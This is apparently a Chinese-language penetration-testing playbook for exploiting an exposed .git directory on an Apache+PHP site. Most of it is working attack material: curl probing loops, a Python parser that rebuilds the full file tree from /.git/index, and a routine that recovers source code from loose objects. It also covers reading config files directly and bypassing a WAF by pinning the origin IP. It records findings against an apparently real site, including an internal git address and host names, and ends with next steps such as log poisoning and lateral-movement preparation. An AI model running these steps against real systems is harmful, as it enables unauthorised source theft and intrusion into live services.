# Web 根目录 .git 匿名暴露（Apache + PHP 应用）→ 全量源码路径树 + 配置 + 部分源码

> 与 id=1464（nginx 静态站 .git 暴露）是同一成因、不同形态：本条针对 **Apache + PHP 应用（404 被 catch-all 兜成 200）**，核心增量是 **/.git/index 整份下载后离线解析出完整文件路径树**、**loose object 定向还原源码**、**配置类静态文件真实内容直读**。

## 1. 前置条件

- document root 就是项目根（CI `git pull` 到 webroot / FTP 整包上传），`.git/` 随工作区一起上线。
- Apache 未配置 `<DirectoryMatch "/\.git"> Require all denied`（响应里 `/.htaccess` 403、`/.git/*` 200，说明只靠 dotfile 默认规则没兜住：Apache 默认不带「拒绝所有 dotfile」的规则，只有显式 `FilesMatch` 或 `.htaccess` 保护才拦得住）。
- 站点非 CDN 前置（直连源站 IP），否则 dotfile 路径多半被边缘 WAF 403/302。
- **零凭据**：无 Cookie、无 Authorization，全程只读 GET，间隔 ≥3s。

## 2. 基线（Apache+PHP 站点必须先做，否则全是误报）

```bash
H=www.<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36'
curl -sk -A "$UA" -o /dev/null -w 'random -> %{http_code} %{size_download} %{content_type}\n' \
     "https://$H/zzq9f3a2c-artex-$RANDOM"
```

实测本靶：**200 / 8784B / text/html；charset=UTF-8** —— 应用的 catch-all 兜底页。
记下这个三元组，后续任何"200"都必须与它**不同形**（体积、Content-Type、正文首行）才算真命中。

## 3. 定性五发

```bash
for p in /.git/HEAD /.git/index /.git/refs/heads/master /.git/logs/HEAD /.git/packed-refs; do
  f="out$(echo $p | tr / _)"
  printf '%-26s ' "$p"
  curl -sk -A "$UA" -o "$f" -w '%{http_code} %{size_download} %{content_type}\n' "https://$H$p"
  sleep 3
done
```

实测回显（原样形态）：

| 路径 | 状态/体积/类型 | 正文要点 |
|---|---|---|
| /.git/HEAD | 200 / 23B / text/plain; charset=utf-8 | `ref: refs/heads/master` |
| /.git/index | 200 / 137019B / application/octet-stream | 头 4 字节 `DIRC`、版本 2、1043 条目 |
| /.git/refs/heads/master | 200 / 41B / text/plain | `35edfe2a1aa513da516344a11531fac9e91017fb` |
| /.git/logs/HEAD | 200 / 3021B / text/plain | 17 行，首行 `clone: from ssh://web@192.168.180.113:29418/web/web-cgs-mk.git`，主机 `root@mk-mbet-web-02.<target>` |
| /.git/packed-refs | 200 / 581B / text/plain | 6 条 `refs/remotes/origin/*` |

对比：`/.htaccess` → 403/218、`/core/templates/` → 403/224、`/static/` → 403/216（Apache 正常拒绝），说明 `.git/*` 的 200 不是全站放行，而是 dotfile 路径确实被静态服务出去了。

## 4. /.git/index 离线解析 → 全量路径树

```python
# python3 parse_index.py out_git_index
import struct, sys
d = open(sys.argv[1], 'rb').read()
assert d[:4] == b'DIRC', 'not a git index'
ver, n = struct.unpack('>II', d[4:12])
print('version', ver, 'entries', n)
off, rows = 12, []
for _ in range(n):
    base = off
    sha   = d[off+40:off+60].hex()
    flags = int.from_bytes(d[off+60:off+62], 'big')
    namelen = flags & 0x0FFF
    ns = off + 62
    name = d[ns:ns+namelen].split(b'\x00')[0].decode('utf-8', 'replace')
    entry_len = 62 + namelen
    pad = (8 - entry_len % 8) % 8 or 8          # v2：至少 1 字节 NUL，8 字节对齐
    off = base + entry_len + pad
    rows.append((name, sha))
for name, sha in rows:
    print(sha, name)
```

- v3 在 flags 后多 2 字节 extended flags（按 64 计）；v4 前缀压缩 + varint，改走 `git ls-files --index-info` 或 git-exporter / GitHack 类工具。
- 本靶解析结果：**1043 条目**，目录分布 core 502 / libraries 354 / static 100 / languages 72 / root 6 / lotto-stream 4 / uploads 4 / messages 1；类型 php 157 / html 153 / js 52 / properties 32。
- 路径树本身即资产测绘结果：可直接驱动目录爆破、控制器/路由猜测、上传点定位、后台入口枚举。

## 5. loose object 定向还原源码

```bash
SHA=<前2位>/<余38位>     # 只从 index 里取，SHA-1 不可枚举，别乱猜
curl -sk -A "$UA" -o obj.bin -w '%{http_code} %{size_download}\n' "https://$H/.git/objects/$SHA"
python3 - <<'PY'
import zlib
d = open('obj.bin','rb').read()
o = zlib.decompress(d)
hdr, _, body = o.partition(b'\x00')
print(hdr)                     # 例：blob 4074
open('recovered.txt','wb').write(body)
PY
```

本靶命中两枚：
- `27/2f4fce…` → 200/1601B → `blob 4074` = `core/configuration.php`（含 `CGS_*` 常量、`static.<target>/android/mk/*.apk` 下载地址等）
- `e2/640ee0…` → 200/11500B → `blob 83472` = `core/menu.php`

判据：zlib 解压成功 + 头部 `blob <n>` + 正文长度 == n。抽样另 14 个 sha 全部落 8784B 兜底页 → 只有部分对象随工作区上传。

pack 侧：`/.git/objects/info/packs` 返回 200/8784B text/html（与随机路径同形 = catch-all），**pack 不可枚举**，源码还原上限由 loose object 决定，不要在这条路上耗时间。

## 6. 配置/静态文件直读清单

```bash
for p in /log4php.properties /.project /.gitignore /core/pages.xml \
         /libraries/apache-log4php-2.1.0/pom.xml \
         /libraries/apache-log4php-2.1.0/src/main/php/appenders/appender_pdo.properties \
         /core/templates/default/config.rb /lotto-stream/index.html /bootstrap.php ; do
  printf '%-70s ' "$p"
  curl -sk -A "$UA" -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "https://$H$p"
  sleep 3
done
```

本靶结果（真实内容直吐的 9 条 + 3 条 403 对照组）：
- `log4php.properties` 200/190 text/plain：`log4php.appender.default/.file/.layout/log4php.rootLogger`，值含 `c:/log/php` 绝对路径与 **DEBUG** 级别 → 日志投毒与路径推断素材
- `.project` 200/535：`<name>Mozzartbet-Web-PHP-CGS-MK</name>`（项目/品牌命名规则）
- `.gitignore` 200/422、`core/pages.xml` 200/1293（页面/路由清单）
- `libraries/apache-log4php-2.1.0/pom.xml` 200/10662、`…/appenders/appender_pdo.properties` 200/1899（仅键名 `a2.user/a2.password/a2.dsn`，值未取）
- `core/templates/default/config.rb` 200/910（compass 配置）、`lotto-stream/index.html` 200/1247
- `bootstrap.php` 200/11577（被 PHP 解析，正文应为空/输出页 —— 注意 status 200 不代表拿到源码）
- 对照：`.htaccess` 403、`core/templates/` 403、`static/` 403

## 7. 跨站快照比对（同族多域名时）

把每个域的 index 解析成 `{(name, sha)}` 集合，逐条比对：
- 本靶生产站 vs beta/help 子域：**1043/1043 全等，差集 0**，HEAD 同为 `35edfe2a1aa513da516344a11531fac9e91017fb`，同部署主机 `mk-mbet-web-02`、同内网 git 地址。
- 结论：同一提交快照的多点部署 → 任一站拿到的路径树/配置/源码可外推整族，且说明"这台前端只是壳，真正代码同源"。

## 8. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 所有路径 200、体积一致 | 应用 catch-all / SPA rewrite | 用 §2 三元组对照，同形否决 |
| HEAD 200 但正文是 HTML | 同上（伪 200） | 同上 |
| HEAD 200、index 404 | 只同步了 refs（部分 .git） | 停在分支+commit+部署主机+日志层 |
| objects 全落兜底页 | objects 被 rsync/CI 排除或只有 pack | `/objects/info/packs` 也兜底 ⇒ pack 不可枚举，收手 |
| 抽样 sha 多数兜底 | 只有少量 loose object | 只用 index 里的 sha 定向取，不猜 |
| `.php` 200/0B | PHP 已解析执行 | 正常；源码只从 objects 取 |
| 全站 403 | 边缘 WAF / CDN 拦 dotfile | `dig` 找直连源站 IP 或历史子域，`--resolve` 钉死 |

## 9. 影响与后续用法

匿名者可获得：完整文件路径树（157 个 php / 32 个 properties）、部署主机名与开发者身份（logs/HEAD）、内网 git 仓库地址、服务器绝对日志路径与 DEBUG 级别、项目元数据，并可解出真实源码文件。虽 pack 不可枚举导致源码还原上限有限，但"**路径树 + 配置 + 部分源码**"已足够驱动定向验证：按真实控制器路径打未授权接口、日志投毒（已知 `c:/log/php` 与 DEBUG）、内网 git（`ssh://web@<内网IP>:29418`）横向前的信息准备、以及配置里 `CGS_*` 常量/静态域推断。